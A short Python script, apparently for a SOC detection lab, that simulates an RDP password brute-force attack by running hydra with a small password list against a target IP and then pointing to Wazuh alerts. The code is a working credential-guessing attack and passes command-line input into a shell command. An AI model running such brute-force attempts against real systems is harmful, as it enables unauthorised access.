import sys
import time
import subprocess

victim_ip = sys.argv[1] if len(sys.argv) > 1 else "192.168.8.22"
passwords = [
    "pass123", "admin12345", "welcome2026", "P@ssw0rd123", 
    "Letmein2026!", "Summer2026!", "Winter2026!", "Secret123!"
]

print(f"[*] Simulating MITRE ATT&CK T1110 (Brute Force) against {victim_ip}:3389...")
for idx, p in enumerate(passwords, 1):
    print(f"[{idx}/{len(passwords)}] Attempting logon for 'administrator' with '{p}'...")
    cmd = f"wsl -e hydra -l administrator -p {p} -t 1 rdp://{victim_ip}"
    subprocess.run(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1.2)

print("[+] Attack simulation finished! Check Wazuh Alerts and SOC Dashboard.")
